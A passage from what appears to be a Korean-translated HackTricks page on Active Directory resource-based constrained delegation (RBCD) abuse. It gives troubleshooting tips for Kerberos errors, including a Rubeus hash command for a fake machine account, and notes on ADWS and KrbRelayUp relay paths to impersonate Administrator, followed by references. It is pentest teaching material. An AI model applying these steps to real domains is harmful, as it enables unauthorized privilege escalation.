- **`KRB_AP_ERR_SKEW`**: 현재 컴퓨터의 시간이 DC의 시간과 다르므로 Kerberos가 제대로 작동하지 않는다는 뜻입니다.
- **`preauth_failed`**: 제공한 사용자 이름과 해시로 로그인할 수 없다는 뜻입니다. 해시를 생성할 때 사용자 이름에 "$"를 넣는 것을 잊었을 수 있습니다(`.\Rubeus.exe hash /password:123456 /user:FAKECOMPUTER$ /domain:domain.local`)
- S4U2Proxy 중 발생하는 **`KDC_ERR_BADOPTION`** : 가장된 계정의 위임 제한, 증거 티켓의 전달 가능 플래그, 그리고 기존 KCD 또는 대상의 RBCD 설명자가 이 홉을 허용하는지 확인하세요. 이는 **KDC 위임 정책 오류**이지, 대상 서비스가 실행 중인지 또는 사용자에게 애플리케이션 수준의 접근 권한이 있는지를 확인하는 테스트가 아닙니다. 등록되지 않은 대상 SPN은 일반적으로 대신 **`KDC_ERR_S_PRINCIPAL_UNKNOWN`** 을 발생시킵니다.<sup>[[21]](#references)[[22]](#references)</sup>

## <span class="translation-source-anchor" id="notes-relays-and-alternatives"></span>참고 사항, 릴레이 및 대안

- LDAP가 필터링되어 있다면 AD Web Services(ADWS)를 통해 RBCD SD를 쓸 수도 있습니다. 자세한 내용:


{{#ref}}
adws-enumeration.md
{{#endref}}

- Kerberos 릴레이 체인은 한 단계로 로컬 SYSTEM 권한을 얻기 위해 RBCD에서 끝나는 경우가 많습니다. 실제 종단 간 예제:


{{#ref}}
../../generic-methodologies-and-resources/pentesting-network/spoofing-llmnr-nbt-ns-mdns-dns-and-wpad-and-relay-attacks.md
{{#endref}}

- LDAP 서명/채널 바인딩이 **비활성화**되어 있고 머신 계정을 만들 수 있다면, **KrbRelayUp** 같은 도구를 사용해 유도한 Kerberos 인증을 LDAP로 릴레이하고 대상 컴퓨터 개체에서 머신 계정의 `msDS-AllowedToActOnBehalfOfOtherIdentity`를 설정한 다음, 호스트 외부에서 S4U를 통해 즉시 **Administrator**를 가장할 수 있습니다.<sup>[[8]](#references)</sup>

## <span class="translation-source-anchor" id="references"></span>참고 자료

- [1] [개를 흔들어라: Active Directory 공격을 위한 리소스 기반 제한 위임 악용](https://eladshamir.com/2019/01/28/Wagging-the-Dog.html)
- [2] [위임에 관한 또 다른 이야기 – harmj0y](https://blog.harmj0y.net/redteaming/another-word-on-delegation/)
- [3] [Kerberos 리소스 기반 제한 위임: 컴퓨터 개체 탈취](https://www.ired.team/offensive-security-experiments/active-directory-kerberos-abuse/resource-based-constrained-delegation-ad-computer-object-take-over-and-privilged-code-execution#modifying-target-computers-ad-object)
- [4] [Netwrix – 리소스 기반 제한 위임 악용](https://netwrix.com/en/resources/blog/resource-based-constrained-delegation-abuse/)
- [5] [Kerberosity가 도메인을 무너뜨리다: 공격 관점의 Kerberos 개요](https://posts.specterops.io/kerberosity-killed-the-domain-an-offensive-kerberos-overview-eb04b1402c61)
- [6] [Impacket rbcd.py(공식)](https://github.com/fortra/impacket/blob/master/examples/rbcd.py)
- [7] [최신 구문을 반영한 간단한 Linux 치트시트](https://tldrbins.github.io/rbcd/)
- [8] [0xdf – HTB Bruno (LDAP 서명 비활성화 → Kerberos 릴레이를 통한 RBCD)](https://0xdf.gitlab.io/2026/02/24/htb-bruno.html)
- [9] [Synacktiv - 도메인 간 및 포리스트 간 RBCD 탐구](https://www.synacktiv.com/en/publications/exploring-cross-domain-cross-forest-rbcd.html)
- [10] [Synacktiv - 도메인 간 및 포리스트 간 RBCD 탐구: 2부](https://www.synacktiv.com/en/publications/exploring-cross-domain-cross-forest-rbcd-part-2.html)
- [11] [Synacktiv Impacket 브랜치 - cross_forest_rbcd](https://github.com/synacktiv/impacket/tree/cross_forest_rbcd)
- [12] [Microsoft Learn - Kerberos 제한 위임 개요](https://learn.microsoft.com/en-us/windows-server/security/kerberos/kerberos-constrained-delegation-overview)
- [13] [Microsoft Open Specifications - 도메인 간 S4U2Self](https://learn.microsoft.com/en-us/openspecs/windows_protocols/ms-sfu/f35b6902-6f5e-4cd0-be64-c50bbaaf54a5)
- [14] [Microsoft 공개 사양 - SamrChangePasswordUser](https://learn.microsoft.com/en-us/openspecs/windows_protocols/ms-samr/9699d8ca-e1a4-433c-a8c3-d7bebeb01476)
- [15] [Microsoft Learn - Kerberos에서 RC4 사용 탐지 및 해결](https://learn.microsoft.com/en-us/windows-server/security/kerberos/detect-remediate-rc4-kerberos)
- [16] [Microsoft Open Specifications – S4U2Proxy 상세 정보](https://learn.microsoft.com/en-us/openspecs/windows_protocols/ms-sfu/bde93b0e-f3c9-4ddf-9cd5-e9c237331c90)
- [17] [James Forshaw - 일반 사용자 계정을 사용한 RBCD 악용](https://www.tiraniddo.dev/2022/05/exploiting-rbcd-using-normal-user.html)
- [18] [Hunter Wade - SPN이 없는 계정에 프로토콜 전환 없이 제한 위임 악용하기](https://hunio.org/security/abusing-constrained-delegation-without-protocol-transition-against-spn-less-accounts/)
- [19] [Sprocket Security - SPN이 없는 계정에 프로토콜 전환 없이 제한 위임 악용하기](https://www.sprocketsecurity.com/blog/abusing-constrained-delegation-without-protocol-transition-against-spn-less-accounts)
- [20] [Impacket PR #2324 - U2U를 사용하는 S4U2Proxy](https://github.com/fortra/impacket/pull/2324)
- [21] [Microsoft MS-SFU - ServicesAllowedToSendForwardedTicketsTo 사용](https://learn.microsoft.com/en-us/openspecs/windows_protocols/ms-sfu/6d76bf10-3c48-4e14-9992-df1bd456455e)
- [22] [Microsoft Learn - Kerberos 이벤트 로깅 사용 설정](https://learn.microsoft.com/en-us/troubleshoot/windows-server/active-directory/enable-kerberos-event-logging)


{{#include ../../banners/hacktricks-training.md}}
